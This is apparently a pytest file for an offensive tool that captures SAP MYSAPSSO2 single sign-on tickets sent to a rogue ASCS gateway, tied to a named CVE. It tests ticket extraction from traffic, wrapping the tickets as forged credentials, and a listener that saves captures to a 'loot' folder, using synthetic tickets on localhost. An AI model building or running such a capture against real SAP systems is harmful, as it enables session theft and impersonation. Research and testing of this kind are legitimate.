#!/usr/bin/env python3
"""Tests for sap_ascs_gw_listener — the CVE-2026-58240 "path 2" capture
of MYSAPSSO2 tickets forwarded to a rogue ASCS gateway.

Offline: the stream extractor + the pipeline wiring (captured ticket →
ForgedTicket(method="ticket_capture") → track_captured_ticket).  Plus one
localhost end-to-end test of the listener socket loop.
"""
from __future__ import annotations

import socket
import time

import pytest

import sap_ascs_gw_listener as lstn
from sap_mysapsso2 import build_ticket, encode_for_cookie


def _ticket(user="VICTIM", client="001", sid="S4H"):
    return build_ticket(user=user, client=client, sid=sid, validity_min=480)


class _FakeState:
    def __init__(self):
        self.tracked = []

    def track_captured_ticket(self, t):
        self.tracked.append(t)


# ===================================================================
# Stream extraction
# ===================================================================

class TestExtract:

    def test_finds_cookie_form_in_http_frame(self):
        tb = _ticket()
        stream = (b"GET /sap/bc/ping HTTP/1.1\r\nHost: x\r\n"
                  b"Cookie: sap-usercontext=y; MYSAPSSO2="
                  + encode_for_cookie(tb).encode()
                  + b"; more=1\r\n\r\n")
        got = lstn.extract_mysapsso2_candidates(stream)
        assert len(got) == 1
        assert got[0][:1] == b"\x02"
        assert got[0] == tb

    def test_finds_cookie_form_with_sap_bang_alphabet(self):
        tb = _ticket()
        # SAP cookie alphabet: '+' -> '!', then url-encoded
        import urllib.parse
        sap = encode_for_cookie(tb).replace("+", "!")
        stream = b"...MYSAPSSO2=" + urllib.parse.quote(sap).encode() + b";..."
        got = lstn.extract_mysapsso2_candidates(stream)
        assert tb in got

    def test_finds_raw_magic_ticket_inline(self):
        tb = _ticket(user="BWREMOTE", sid="S4H")
        stream = b"\x00\x01SNC-ENVELOPE\x00" + tb + b"\xde\xad\xbe\xef"
        got = lstn.extract_mysapsso2_candidates(stream)
        assert any(g.startswith(b"\x024103") for g in got)
        # the recovered blob must parse back to the same user
        from sap_mysapsso2 import parse_ticket
        assert any(parse_ticket(g).get("user") == "BWREMOTE" for g in got)

    def test_no_false_positive_on_plain_traffic(self):
        assert lstn.extract_mysapsso2_candidates(
            b"GET / HTTP/1.1\r\nUser-Agent: curl\r\n\r\n") == []
        assert lstn.extract_mysapsso2_candidates(b"\x02not-a-codepage") == []


# ===================================================================
# Pipeline wiring
# ===================================================================

class TestIngest:

    def test_build_captured_ticket_sets_method(self):
        ft = lstn.build_captured_ticket(_ticket(user="DDIC"), source="10.0.0.9:3300")
        assert ft is not None
        assert ft.method == "ticket_capture"
        assert ft.user == "DDIC"
        assert ft.sid == "S4H"
        assert "rogue ASCS_GW" in ft.label

    def test_ingest_tracks_on_state(self):
        tb = _ticket(user="VICTIM")
        stream = b"Cookie: MYSAPSSO2=" + encode_for_cookie(tb).encode() + b";"
        state = _FakeState()
        out = lstn.ingest_capture(stream, source="10.0.0.9:3300", state=state)
        assert len(out) == 1
        assert out[0].method == "ticket_capture"
        assert len(state.tracked) == 1
        assert state.tracked[0].user == "VICTIM"

    def test_ingest_no_tickets_is_noop(self):
        state = _FakeState()
        out = lstn.ingest_capture(b"nothing here", source="x", state=state)
        assert out == []
        assert state.tracked == []


# ===================================================================
# Listener socket loop (localhost)
# ===================================================================

def test_listener_captures_forwarded_ticket(tmp_path):
    tb = _ticket(user="AUDITOR", sid="S4H")
    state = _FakeState()
    listener = lstn.AscsGwCaptureListener(
        bind_host="127.0.0.1", bind_port=0, state=state,
        loot_dir=str(tmp_path), conn_timeout=2.0)
    listener.start()
    try:
        port = listener.bind_port
        assert port > 0
        # Simulate a fooled AS forwarding an HTTP frame carrying the cookie
        frame = (b"POST /sap/bc/soap/rfc HTTP/1.1\r\nCookie: MYSAPSSO2="
                 + encode_for_cookie(tb).encode() + b"\r\n\r\n")
        c = socket.create_connection(("127.0.0.1", port), timeout=3)
        c.sendall(frame)
        c.close()
        # give the handler a moment
        deadline = time.time() + 5
        while time.time() < deadline and not listener.captured_tickets:
            time.sleep(0.1)
    finally:
        listener.stop()

    assert len(listener.captured_tickets) == 1
    ft = listener.captured_tickets[0]
    assert ft.user == "AUDITOR"
    assert ft.method == "ticket_capture"
    assert len(state.tracked) == 1
    assert len(listener.raw_captures) == 1
    # raw frame persisted to loot
    peer, nbytes, path = listener.raw_captures[0]
    assert nbytes == len(frame)
    assert path and tmp_path.as_posix() in path
